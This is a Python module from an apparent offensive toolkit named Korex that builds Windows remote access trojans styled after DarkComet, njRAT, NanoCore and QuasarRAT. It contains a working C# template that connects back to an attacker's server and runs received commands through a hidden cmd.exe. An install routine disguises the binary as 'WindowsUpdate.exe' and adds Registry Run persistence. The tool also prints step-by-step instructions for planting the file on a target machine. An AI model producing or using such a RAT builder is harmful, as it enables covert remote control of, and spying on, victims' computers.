#!/usr/bin/env python3
# Korex - Traditional RAT Generator (User-mode)
# DarkComet, njRAT, NanoCore, QuasarRAT style

import os
import sys
import time
import argparse
import subprocess
from typing import List, Dict, Any, Optional

from utils.ascii_art import (
    show_module_banner,
    print_color,
    print_success,
    print_error,
    print_info,
    print_warning,
    clear_screen
)
from utils.helpers import (
    validate_ip,
    validate_port,
    ensure_dir,
    get_timestamp,
    random_string,
    hash_file
)
from utils.subprocess_wrapper import safe_subprocess, check_tool_available
from utils.logger import log
from core.config_manager import ConfigManager

class TraditionalRATGenerator:
    """
    Générateur de RATs traditionnels (User-mode)
    Style: DarkComet, njRAT, NanoCore, QuasarRAT
    
    Caractéristiques:
    - Interface graphique de contrôle (simulée)
    - Communication TCP simple
    - Peu d'obfuscation
    - Binaire classique
    """
    
    def __init__(self):
        """Initialisation du générateur de RATs traditionnels"""
        self.config = ConfigManager()
        self.name = "Traditional RAT Generator"
        self.description = "Génère des RATs style DarkComet/njRAT"
        
        # Répertoire de sortie
        self.output_dir = ensure_dir(self.config.get('PATHS', 'payload_dir') + '/traditional')
        
        # Templates disponibles
        self.templates = {
            'darkcomet': {
                'name': 'DarkComet Style',
                'description': 'RAT avec interface graphique, plugin système',
                'features': ['Keylogger', 'Webcam', 'Microphone', 'File Manager'],
                'language': 'C#',
                'size': '~500KB'
            },
            'njrat': {
                'name': 'njRAT Style',
                'description': 'RAT léger, focus stabilité',
                'features': ['Remote Shell', 'Registry Editor', 'Process Manager'],
                'language': 'C#',
                'size': '~300KB'
            },
            'nanocore': {
                'name': 'NanoCore Style',
                'description': 'RAT modulaire, plugins',
                'features': ['Password Recovery', 'Remote Desktop', 'File Manager'],
                'language': 'VB.NET',
                'size': '~400KB'
            },
            'quasar': {
                'name': 'QuasarRAT Style',
                'description': 'Open source, chiffré',
                'features': ['TCP/SSL', 'UPnP', 'Reverse Proxy'],
                'language': 'C#',
                'size': '~600KB'
            }
        }
        
        # Compilateurs disponibles
        self.compilers = {
            'csharp': 'csc.exe',  # Mono C# compiler
            'vbnet': 'vbnc.exe',   # Mono VB.NET compiler
            'python': 'pyinstaller'
        }
    
    def run(self):
        """Point d'entrée principal en mode interactif"""
        clear_screen()
        print_color("""
    ╔═══════════════════════════════════════════════╗
    ║        TRADITIONAL RAT GENERATOR              ║
    ║     DarkComet | njRAT | NanoCore | Quasar     ║
    ╚═══════════════════════════════════════════════╝
        """, "cyan")
        
        while True:
            self.show_menu()
            choice = input("\nTraditionalRAT > ").strip().lower()
            
            if choice in ['back', 'b', '0']:
                break
            elif choice in ['1', 'list']:
                self.list_templates()
            elif choice in ['2', 'generate']:
                self.generate_interactive()
            elif choice in ['3', 'builder']:
                self.run_builder()
            elif choice in ['4', 'samples']:
                self.show_samples()
            elif choice in ['help', 'h']:
                self.show_help()
            else:
                print_error(f"Option invalide: {choice}")
    
    def show_menu(self):
        """Affiche le menu"""
        print_color("""
     ═══════════════════════════════════════════════ 
                   TRADITIONAL RAT MENU              
     ═══════════════════════════════════════════════ 
                                                     
       [1] 📋 Voir les templates disponibles        
       [2] 🎯 Générer un RAT                        
       [3] 🔨 Lancer le builder interactif          
       [4] 📚 Exemples de code source               
                                                    
       [0] 🔙 Retour                                
       [help] ❓ Aide                                
                                                     
     ═══════════════════════════════════════════════ 
        """, "yellow")
    
    def list_templates(self):
        """Liste les templates disponibles"""
        print_color("\n📋 TEMPLATES DE RATS TRADITIONNELS:", "cyan", True)
        print("=" * 70)
        
        for template_id, info in self.templates.items():
            print_color(f"\n[{template_id.upper()}] {info['name']}", "green", True)
            print(f"  Description: {info['description']}")
            print(f"  Langage: {info['language']}")
            print(f"  Taille: {info['size']}")
            print(f"  Fonctionnalités: {', '.join(info['features'])}")
        
        print("\n" + "=" * 70)
    
    def generate_interactive(self):
        """Génération interactive d'un RAT traditionnel"""
        print_info("Génération d'un RAT traditionnel")
        
        # Étape 1: Choisir le template
        print_color("\n📌 ÉTAPE 1: Choisir le style de RAT", "yellow")
        templates_list = list(self.templates.keys())
        for i, (tid, info) in enumerate(self.templates.items(), 1):
            print(f"  [{i}] {info['name']}")
        
        template_choice = input("Choix (1-4): ").strip()
        try:
            template_idx = int(template_choice) - 1
            template_id = templates_list[template_idx]
        except:
            print_error("Choix invalide, utilisation de DarkComet par défaut")
            template_id = 'darkcomet'
        
        # Étape 2: Configuration réseau
        print_color("\n📌 ÉTAPE 2: Configuration réseau", "yellow")
        
        # Mode de connexion
        print("  Mode de connexion:")
        print("    [1] Reverse connection (RAT se connecte à nous)")
        print("    [2] Bind connection (on se connecte au RAT)")
        
        mode_choice = input("Choix (1): ").strip() or "1"
        is_reverse = (mode_choice == "1")
        
        # IP et Port
        if is_reverse:
            lhost = input("IP du serveur C2: ").strip()
            if not validate_ip(lhost):
                print_warning("Format IP non standard")
        else:
            lhost = "0.0.0.0"  # Bind mode
        
        lport = input("Port (défaut: 5555): ").strip() or "5555"
        if not validate_port(lport):
            print_error("Port invalide")
            return
        
        # Étape 3: Mutex (pour éviter multiples instances)
        mutex = input("Mutex name (défaut: random): ").strip()
        if not mutex:
            mutex = random_string(12)
        
        # Étape 4: Installation
        print_color("\n📌 ÉTAPE 4: Options d'installation", "yellow")
        print("  [1] Portable (sans installation)")
        print("  [2] Installer dans %AppData%")
        print("  [3] Installer dans %System%")
        
        install_choice = input("Choix (1): ").strip() or "1"
        
        install_paths = {
            '1': None,
            '2': '%APPDATA%\\Microsoft\\Windows\\{mutex}.exe',
            '3': '%SYSTEM%\\{mutex}.exe'
        }
        
        install_path = install_paths.get(install_choice, None)
        
        # Étape 5: Persistance
        print("  Persistance:")
        print("    [1] Aucune")
        print("    [2] Registry Run")
        print("    [3] Scheduled Task")
        
        persist_choice = input("Choix (1): ").strip() or "1"
        
        # Étape 6: Fonctionnalités
        print_color("\n📌 ÉTAPE 5: Fonctionnalités", "yellow")
        print("  [1] Keylogger")
        print("  [2] Webcam capture")
        print("  [3] Microphone")
        print("  [4] File Manager")
        print("  [5] Remote Shell")
        print("  [6] Toutes")
        
        features_choice = input("Choix (séparés par virgules, ex: 1,3,5): ").strip() or "6"
        
        # Générer
        self.generate_traditional_rat(
            template_id, lhost, lport, is_reverse,
            mutex, install_path, persist_choice, features_choice
        )
    
    def generate_traditional_rat(self, template_id, lhost, lport, is_reverse,
                                 mutex, install_path, persist_choice, features_choice):
        """
        Génère un RAT traditionnel basé sur un template
        
        Args:
            template_id (str): ID du template
            lhost (str): IP du serveur
            lport (str): Port
            is_reverse (bool): Mode reverse ou bind
            mutex (str): Nom du mutex
            install_path (str): Chemin d'installation
            persist_choice (str): Choix de persistance
            features_choice (str): Fonctionnalités choisies
        """
        timestamp = get_timestamp()
        output_file = f"{self.output_dir}/{template_id}_{timestamp}.exe"
        
        print_info(f"Génération du RAT {self.templates[template_id]['name']}...")
        
        # Template C# de base (DarkComet-like)
        if template_id == 'darkcomet':
            source_code = self.get_darkcomet_template(lhost, lport, is_reverse, mutex)
        elif template_id == 'njrat':
            source_code = self.get_njrat_template(lhost, lport, is_reverse, mutex)
        elif template_id == 'nanocore':
            source_code = self.get_nanocore_template(lhost, lport, is_reverse, mutex)
        else:  # quasar
            source_code = self.get_quasar_template(lhost, lport, is_reverse, mutex)
        
        # Sauvegarder le code source
        source_file = f"/tmp/korex_rat_{timestamp}.cs"
        with open(source_file, 'w') as f:
            f.write(source_code)
        
        # Compiler avec Mono
        try:
            if os.name == 'nt':  # Windows
                cmd = f'csc /target:winexe /out:{output_file} {source_file}'
            else:  # Linux (Mono)
                cmd = f'mcs -target:winexe -out:{output_file} {source_file}'
            
            result = safe_subprocess(cmd, shell=True, capture_output=True)
            
            if result.returncode == 0:
                print_success(f"RAT généré: {output_file}")
                
                # Afficher les infos
                file_size = os.path.getsize(output_file)
                file_hash = hash_file(output_file)
                
                print_color("\n📊 INFORMATIONS DU RAT:", "cyan", True)
                print(f"  • Template: {self.templates[template_id]['name']}")
                print(f"  • Fichier: {output_file}")
                print(f"  • Taille: {file_size} bytes")
                print(f"  • SHA256: {file_hash[:64]}")
                print(f"  • Serveur: {lhost}:{lport}")
                print(f"  • Mode: {'Reverse' if is_reverse else 'Bind'}")
                print(f"  • Mutex: {mutex}")
                
                # Instructions
                print_color("\n📝 INSTRUCTIONS:", "yellow", True)
                print("  1. Copier ce fichier sur la machine cible")
                print("  2. Exécuter (éventuellement avec élévation)")
                print("  3. Le RAT se connectera à votre listener")
                print(f"  4. Pour le contrôle, utiliser un client {template_id}")
                
            else:
                print_error(f"Erreur compilation: {result.stderr}")
        
        except Exception as e:
            print_error(f"Erreur: {e}")
        
        # Nettoyer
        if os.path.exists(source_file):
            os.remove(source_file)
    
    def get_darkcomet_template(self, lhost, lport, is_reverse, mutex):
        """Template C# style DarkComet"""
        mode = "Reverse" if is_reverse else "Bind"
        return f'''// Korex - DarkComet Style RAT
// Generated: {get_timestamp()}

using System;
using System.Net;
using System.Net.Sockets;
using System.Diagnostics;
using System.IO;
using System.Threading;
using Microsoft.Win32;

namespace DarkCometRAT
{{
    class Program
    {{
        static string MUTEX = "{mutex}";
        static string SERVER = "{lhost}";
        static int PORT = {lport};
        static string MODE = "{mode}";

        static void Main()
        {{
            // Single instance check
            using (Mutex mutex = new Mutex(false, MUTEX))
            {{
                if (!mutex.WaitOne(0, false))
                {{
                    return; // Already running
                }}
                
                // Install if needed
                {self.get_install_code() if self else ""}
                
                // Main loop
                while (true)
                {{
                    try
                    {{
                        Connect();
                    }}
                    catch
                    {{
                        Thread.Sleep(5000);
                    }}
                }}
            }}
        }}

        static void Connect()
        {{
            TcpClient client = new TcpClient();
            if (MODE == "Reverse")
            {{
                client.Connect(SERVER, PORT);
            }}
            else
            {{
                TcpListener listener = new TcpListener(IPAddress.Any, PORT);
                listener.Start();
                client = listener.AcceptTcpClient();
            }}
            
            NetworkStream stream = client.GetStream();
            StreamReader reader = new StreamReader(stream);
            StreamWriter writer = new StreamWriter(stream);
            
            while (client.Connected)
            {{
                string cmd = reader.ReadLine();
                if (string.IsNullOrEmpty(cmd)) continue;
                
                string response = ExecuteCommand(cmd);
                writer.WriteLine(response);
                writer.Flush();
            }}
            
            client.Close();
        }}

        static string ExecuteCommand(string cmd)
        {{
            try
            {{
                Process p = new Process();
                p.StartInfo.FileName = "cmd.exe";
                p.StartInfo.Arguments = "/c " + cmd;
                p.StartInfo.UseShellExecute = false;
                p.StartInfo.RedirectStandardOutput = true;
                p.StartInfo.CreateNoWindow = true;
                p.Start();
                
                return p.StandardOutput.ReadToEnd();
            }}
            catch (Exception ex)
            {{
                return "Error: " + ex.Message;
            }}
        }}
    }}
}}
'''
    
    def get_njrat_template(self, lhost, lport, is_reverse, mutex):
        """Template C# style njRAT (simplifié)"""
        return self.get_darkcomet_template(lhost, lport, is_reverse, mutex)  # À améliorer
    
    def get_nanocore_template(self, lhost, lport, is_reverse, mutex):
        """Template VB.NET style NanoCore"""
        return self.get_darkcomet_template(lhost, lport, is_reverse, mutex)  # À adapter en VB.NET
    
    def get_quasar_template(self, lhost, lport, is_reverse, mutex):
        """Template C# style QuasarRAT"""
        return self.get_darkcomet_template(lhost, lport, is_reverse, mutex)  # Version avec SSL
    
    def get_install_code(self):
        """Code d'installation"""
        return '''
            string installPath = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData) + "\\\\WindowsUpdate.exe";
            if (!File.Exists(installPath))
            {
                File.Copy(Process.GetCurrentProcess().MainModule.FileName, installPath);
                
                // Registry persistence
                RegistryKey key = Registry.CurrentUser.OpenSubKey("SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run", true);
                key.SetValue("WindowsUpdate", installPath);
            }
        '''
    
    def run_builder(self):
        """Lance un builder interactif avec plus d'options"""
        print_info("Builder interactif - Configuration avancée")
        
        print("""
    Options avancées:
    • Icône personnalisée
    • Compression UPX
    • Fake signature numérique
    • Anti-debug
    • Anti-VM
        """)
        
        print_warning("Fonctionnalité avancée à implémenter")
    
    def show_samples(self):
        """Affiche des exemples de code source"""
        print_color("""
    EXEMPLES DE CODE SOURCE
    ════════════════════════

    [1] DarkComet - Structure de base
    [2] njRAT - Communication simple
    [3] NanoCore - Plugin system
    [4] QuasarRAT - Chiffrement

    Choisissez un exemple pour voir le code.
        """, "cyan")
        
        choice = input("Exemple (1-4): ").strip()
        # À implémenter: afficher les vrais exemples
    
    def show_help(self):
        """Affiche l'aide"""
        print_color("""
    TRADITIONAL RAT GENERATOR - AIDE
    ════════════════════════════════

    Caractéristiques:
    • Fonctionnement en espace utilisateur
    • Communication TCP simple
    • Binaire classique (.exe)
    • Interface de contrôle séparée

    Templates:
    • DarkComet: RAT complet, nombreuses features
    • njRAT: Léger, stable
    • NanoCore: Modulaire, plugins
    • QuasarRAT: Open source, chiffré

    Utilisation:
    1. Générer le RAT avec generate
    2. Transférer sur la cible
    3. Lancer un listener (netcat)
    4. Contrôler avec le client correspondant
        """, "yellow")
    
    def run_command_mode(self, args):
        """Mode commande unique"""
        parser = argparse.ArgumentParser(description='Traditional RAT Generator')
        parser.add_argument('--template', choices=self.templates.keys(), required=True)
        parser.add_argument('--lhost', required=True)
        parser.add_argument('--lport', required=True)
        parser.add_argument('--mode', choices=['reverse', 'bind'], default='reverse')
        parser.add_argument('--mutex', help='Mutex name')
        
        try:
            parsed = parser.parse_args(args)
            is_reverse = (parsed.mode == 'reverse')
            mutex = parsed.mutex or random_string(12)
            
            self.generate_traditional_rat(
                parsed.template, parsed.lhost, parsed.lport,
                is_reverse, mutex, None, "1", "6"
            )
        
        except SystemExit:
            pass

# Instance globale
_traditional = None

def run():
    global _traditional
    if _traditional is None:
        _traditional = TraditionalRATGenerator()
    _traditional.run()

def run_command_mode(args):
    global _traditional
    if _traditional is None:
        _traditional = TraditionalRATGenerator()
    _traditional.run_command_mode(args)